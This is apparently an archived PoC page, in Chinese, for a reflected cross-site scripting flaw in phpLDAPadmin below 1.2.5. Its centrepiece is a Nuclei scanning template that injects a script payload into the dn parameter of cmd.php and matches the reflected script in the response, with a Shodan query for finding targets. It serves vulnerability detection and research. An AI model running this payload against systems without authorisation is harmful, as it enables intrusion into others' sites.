---
title: 'phpldapadmin-xss: PHP LDAP Admin < 1.2.5 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: phpldapadmin_project
product: phpldapadmin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phpldapadmin-xss.yaml
biupoc_url: https://poc.biu.life/ti/8c4F0d4ejCbmaqWG9OgDcE2b2auENbZkJZXJwFPRCodvJS1xP9mj__uKwwVO8yhHdAKXI2gH5EdsYQUF18zNaUBBlTE-miuck-QpS0aKohOWL2le3Q
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/phpldapadmin_xss/
- https://www.exploit-db.com/exploits/36655
- https://www.redguard.ch/blog/2024/12/19/security-advisory-phpldapadmin/
- https://pentest-tools.com/vulnerabilities-exploits/phpldapadmin-125-multiple-xss-vulnerabilities-windows_10183
- https://nvd.nist.gov/vuln/detail/CVE-2018-12689
- https://github.com/leenooks/phpLDAPadmin
- https://security.snyk.io/vuln/SNYK-ALPINE317-PHPLDAPADMIN-5425045
- https://github.com/leenooks/phpLDAPadmin/issues/130
- https://pentest-tools.com/vulnerabilities-exploits/phpldapadmin-123-reflected-xss_28467
---

# phpldapadmin-xss: PHP LDAP Admin < 1.2.5 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8c4F0d4ejCbmaqWG9OgDcE2b2auENbZkJZXJwFPRCodvJS1xP9mj__uKwwVO8yhHdAKXI2gH5EdsYQUF18zNaUBBlTE-miuck-QpS0aKohOWL2le3Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：phpldapadmin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PHP LDAP Admin is vulnerable to XSS.

## PoC

```yaml
id: phpldapadmin-xss

info:
  name: PHP LDAP Admin < 1.2.5 - Cross-Site Scripting
  author: GodfatherOrwa,herry
  severity: medium
  description: PHP LDAP Admin is vulnerable to XSS.
  reference:
    - https://twitter.com/GodfatherOrwa/status/1701392754251563477
  classification:
    cpe: cpe:2.3:a:phpldapadmin_project:phpldapadmin:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 9
    vendor: phpldapadmin_project
    product: phpldapadmin
    shodan-query: html:"phpLDAPadmin"
  tags: php,phpldapadmin,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}"
      - "{{BaseURL}}{{path}}/cmd.php?cmd=template_engine&dn=%27%22()%26%25%3Czzz%3E%3Cscript%3Ealert(document.domain)%3C/script%3E&meth=ajax&server_id=1"
      - "{{BaseURL}}{{path}}/index.php?redirect=true&meth=ajax"

    attack: pitchfork
    payloads:
      path:
        - /
        - /htdocs/index.php
        - /phpldapadmin

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<script>alert(document.domain)</script>"
          - "No such entry"
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100d91d5486cceaae8776537f86f7d1cdebe06f2f98c97007f34823f4ee8864397402201096816543c86cf7e1d90faedb109679a17f55171d998057773c3e49a89cd60c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_phpldapadmin-xss-php-ldap-admin-1-2-5-cross-site-scripting.yaml`](../../pocs/2025/2025_phpldapadmin-xss-php-ldap-admin-1-2-5-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phpldapadmin-xss.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/phpldapadmin_xss/
- https://www.exploit-db.com/exploits/36655
- https://www.redguard.ch/blog/2024/12/19/security-advisory-phpldapadmin/
- https://pentest-tools.com/vulnerabilities-exploits/phpldapadmin-125-multiple-xss-vulnerabilities-windows_10183
- https://nvd.nist.gov/vuln/detail/CVE-2018-12689
- https://github.com/leenooks/phpLDAPadmin
- https://security.snyk.io/vuln/SNYK-ALPINE317-PHPLDAPADMIN-5425045
- https://github.com/leenooks/phpLDAPadmin/issues/130
- https://pentest-tools.com/vulnerabilities-exploits/phpldapadmin-123-reflected-xss_28467
